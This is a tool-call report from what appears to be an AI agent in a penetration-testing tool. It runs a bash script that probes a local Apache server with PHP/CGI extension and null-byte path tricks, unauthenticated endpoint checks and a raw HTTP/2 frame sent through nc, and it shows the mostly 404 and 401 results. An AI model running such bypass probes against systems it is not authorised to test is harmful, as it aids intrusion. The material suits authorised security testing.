# Tool Call Report: bash

## Basic Info

- **Tool**: bash
- **Task**: 1-16
- **Identifier**: php_handler_proxy_vectors_test
- **Call ID**: 3Ix3NNXLrcN4BYqU9F0jhPrJts4

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
command: |-
    #!/bin/bash
    echo "=== V1: PHP handler on /icons/ paths (AddType mapping) ==="
    for p in "/icons/README.php" "/icons/README.php5" "/icons/README.phtml" "/icons/README.phar" "/icons/README.php7"; do
      code=$(curl -s -o /tmp/v1 -w "%{http_code}" --connect-timeout 2 --max-time 3 "http://127.0.0.1:32829${p}" 2>/dev/null)
      size=$(wc -c < /tmp/v1 2>/dev/null || echo 0)
      if [ "$code" != "401" ] && [ "$code" != "404" ] && [ "$code" != "403" ]; then
        echo "  DIFF! $p -> HTTP $code size=$size"
        echo "    BODY: $(head -c 200 /tmp/v1)"
      else
        echo "  $p -> HTTP $code size=$size"
      fi
    done
    echo ""

    echo "=== V1b: PHP handler with null byte ==="
    for p in "/icons/README.php%00" "/icons/README.phtml%00" "/icons/README.phar%00"; do
      code=$(curl -s -o /tmp/v1b -w "%{http_code}" --connect-timeout 2 --max-time 3 "http://127.0.0.1:32829${p}" 2>/dev/null)
      size=$(wc -c < /tmp/v1b 2>/dev/null || echo 0)
      echo "  $p -> HTTP $code size=$size"
    done
    echo ""

    echo "=== V2: AddHandler mappings (.cgi/.pl/.py) ==="
    for p in "/icons/README.cgi" "/icons/README.pl" "/icons/README.py" "/icons/README.cgi%00" "/icons/README.pl%00" "/icons/README.py%00"; do
      code=$(curl -s -o /tmp/v2 -w "%{http_code}" --connect-timeout 2 --max-time 3 "http://127.0.0.1:32829${p}" 2>/dev/null)
      size=$(wc -c < /tmp/v2 2>/dev/null || echo 0)
      if [ "$code" != "401" ] && [ "$code" != "404" ] && [ "$code" != "403" ]; then
        echo "  DIFF! $p -> HTTP $code size=$size"
        echo "    BODY: $(head -c 200 /tmp/v2)"
      else
        echo "  $p -> HTTP $code size=$size"
      fi
    done
    echo ""

    echo "=== V3: multipart/form-data POST to /icons/ ==="
    code=$(curl -s -o /tmp/v3 -w "%{http_code}" --connect-timeout 2 --max-time 3 -X POST -H "Content-Type: multipart/form-data; boundary=----WebKitFormBoundary7MA4YWxkTrZu0gW" --data "------WebKitFormBoundary7MA4YWxkTrZu0gW
    Content-Disposition: form-data; name=\"test\"

    hello
    ------WebKitFormBoundary7MA4YWxkTrZu0gW--" "http://127.0.0.1:32829/icons/README" 2>/dev/null)
    size=$(wc -c < /tmp/v3 2>/dev/null || echo 0)
    echo "  POST /icons/README multipart -> HTTP $code size=$size"
    if [ "$code" != "401" ] && [ "$code" != "404" ] && [ "$code" != "403" ]; then
      echo "    BODY: $(head -c 200 /tmp/v3)"
    fi
    echo ""

    echo "=== V4: Proxy-native endpoints (recheck without auth) ==="
    for p in "/debug" "/health" "/metrics" "/.well-known/security.txt" "/robots.txt" "/favicon.ico"; do
      code=$(curl -s -o /tmp/v4 -w "%{http_code}" --connect-timeout 2 --max-time 3 "http://127.0.0.1:32829${p}" 2>/dev/null)
      size=$(wc -c < /tmp/v4 2>/dev/null || echo 0)
      if [ "$code" != "401" ] && [ "$code" != "500" ]; then
        echo "  DIFF! $p -> HTTP $code size=$size"
        echo "    BODY: $(head -c 150 /tmp/v4)"
      else
        echo "  $p -> HTTP $code size=$size"
      fi
    done
    echo ""

    echo "=== V5: HTTP/2 PRI frame raw ==="
    printf 'PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n' | timeout 3 nc 127.0.0.1 32829 | head -c 300
    echo ""
    echo "=== V5 done ==="
shell: ""
timeout: 20
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] Auto-detected linux, using bash shell
[info] Executing bash login shell with 20 seconds timeout
[info] Bash binary: bash
[info] Script file: /home/djx/yakit-projects/temp/ai_bash_script_3721524687.sh
[info] Stdout(stream):
=== V1: PHP handler on /icons/ paths (AddType mapping) ===
  /icons/README.php -> HTTP 404 size=292
  /icons/README.php5 -> HTTP 404 size=293
  /icons/README.phtml -> HTTP 404 size=294
  /icons/README.phar -> HTTP 404 size=293
  /icons/README.php7 -> HTTP 404 size=293

=== V1b: PHP handler with null byte ===
  /icons/README.php%00 -> HTTP 404 size=292
  /icons/README.phtml%00 -> HTTP 404 size=294
  /icons/README.phar%00 -> HTTP 404 size=293

=== V2: AddHandler mappings (.cgi/.pl/.py) ===
  /icons/README.cgi -> HTTP 404 size=292
  /icons/README.pl -> HTTP 404 size=291
  /icons/README.py -> HTTP 404 size=291
  /icons/README.cgi%00 -> HTTP 404 size=292
  /icons/README.pl%00 -> HTTP 404 size=291
  /icons/README.py%00 -> HTTP 404 size=291

=== V3: multipart/form-data POST to /icons/ ===
  POST /icons/README multipart -> HTTP 200 size=5108
    BODY: Public Domain Icons

     These icons were originally made for Mosaic for X and have been
     included in the NCSA httpd and Apache server distributions in the
     past. They are in the public domai

=== V4: Proxy-native endpoints (recheck without auth) ===
  /debug -> HTTP 401 size=459
  /health -> HTTP 401 size=459
  /metrics -> HTTP 401 size=459
  /.well-known/security.txt -> HTTP 401 size=459
  /robots.txt -> HTTP 401 size=459
  /favicon.ico -> HTTP 401 size=459

=== V5: HTTP/2 PRI frame raw ===
HTTP/1.1 400 Bad Request
Date: Fri, 04 Dec 2026 10:59:12 GMT
Server: Apache/2.4.25 (Debian)
Content-Length: 302
Connection: close
Content-Type: text/html; charset=iso-8859-1

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>400 Bad Request</title>
</head><body>
<h1>Bad R
=== V5 done ===

[info] Execution completed in 0s
``````````

## STDERR

(empty)
